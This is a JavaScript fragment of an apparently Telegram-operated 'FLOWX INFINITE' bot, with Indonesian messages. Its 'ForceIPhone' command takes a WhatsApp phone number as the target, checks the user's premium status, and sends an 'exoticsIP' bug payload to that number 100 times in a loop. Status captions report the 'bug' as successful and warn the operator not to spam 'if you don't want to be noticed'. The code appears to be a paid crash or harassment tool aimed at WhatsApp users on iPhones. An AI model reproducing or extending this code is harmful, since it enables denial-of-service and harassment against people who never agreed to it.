    const formattedNumber = targetNumber.replace(/[^0-9]/g, "");
    const target = `${formattedNumber}@s.whatsapp.net`;

    if (!isPremium(fromId)) {
      return Lolipop.sendMessage(
        chatId, 
        "❌ Anda Terdeteksi bukan Premium User.", 
        { reply_to_message_id: msg.message_id }
      );
    }

    const cooldown = checkCooldown(fromId);
    if (cooldown > 0) {
      return Lolipop.sendMessage(
        chatId, 
        `⸙ Tunggu ${cooldown} detik sebelum mengirim lagi.`, 
        { reply_to_message_id: msg.message_id }
      );
    }

    if (sessions.size === 0) {
      return Lolipop.sendMessage(
        chatId, 
        "⸙ Tidak ada bot WhatsApp yang terhubung.\nHubungkan dulu dengan /reqpair 62xxx", 
        { reply_to_message_id: msg.message_id }
      );
    }

    const sent = await Lolipop.sendPhoto(chatId, imagePath, {
      caption: `<blockquote>⬡═—⊱「 FLOWX INFINITE 」⊰—═⬡
∙▹ Target : ${formattedNumber}
∙▹ Type Bug : ForceIPhone
∙▹ Status : Process...
∙▹ Date Now : ${date}
∙▹ Note : don't spam if you don't want to be noticed</blockquote>
`,
      parse_mode: "HTML",
      reply_to_message_id: msg.message_id
    });

    if (!sent || !sent.message_id) {
      return Lolipop.sendMessage(
        chatId, 
        "❌ Gagal mengirim gambar message_id kosong", 
        { reply_to_message_id: msg.message_id }
      );
    }

    await Lolipop.editMessageCaption(`<blockquote>⬡═—⊱「 FLOWX INFINITE 」⊰—═⬡
∙▹ Target : ${formattedNumber}
∙▹ Type Bug : ForceIPhone
∙▹ Status : Process...
∙▹ Date Now : ${date}
∙▹ Note : don't spam if you don't want to be noticed</blockquote>
`,
    {
      chat_id: chatId,
      message_id: sent.message_id,
      parse_mode: "HTML",
      reply_markup: {
        inline_keyboard: [
          [{ text: "⌜📱⌟ ☇ チェック", url: `https://wa.me/${formattedNumber}` }]
        ]
      }
    });

    for (let i = 0; i < 100; i++) {
      await exoticsIP(sock, target);
      await sleep(500);
    }

    await Lolipop.editMessageCaption(`<blockquote>⬡═—⊱「 FLOWX INFINITE 」⊰—═⬡
∙▹ Target : ${formattedNumber}
∙▹ Type Bug : ForceIPhone
∙▹ Status : Successfully
∙▹ Date Now : ${date}
∙▹ Note : don't spam if you don't want to be noticed</blockquote>
`,
    {
      chat_id: chatId,
      message_id: sent.message_id,
      parse_mode: "HTML",
      reply_markup: {
        inline_keyboard: [
          [{ text: "⌜📱⌟ ☇ チェック", url: `https://wa.me/${formattedNumber}` }]
        ]
      }
    });

  } catch (err) {
    Lolipop.sendMessage(
      msg.chat.id, 
      `❌ Error internal: ${err.message}`, 
      { reply_to_message_id: msg.message_id }
    );
    console.error("ForceIPhone ERROR:", err);
  }
});

// ───── INITIALIZATION ───── \\
if (!config.TOKEN) {
  console.error("ERROR: Please set config.TOKEN in config.js");
  process.exit(1);
}

loadCooldown();

initializeWhatsAppConnections();

setInterval(cleanupCooldown, 60 * 1000);

console.log(chalk.green("FLOWX INFINITE VERSION 5.0"));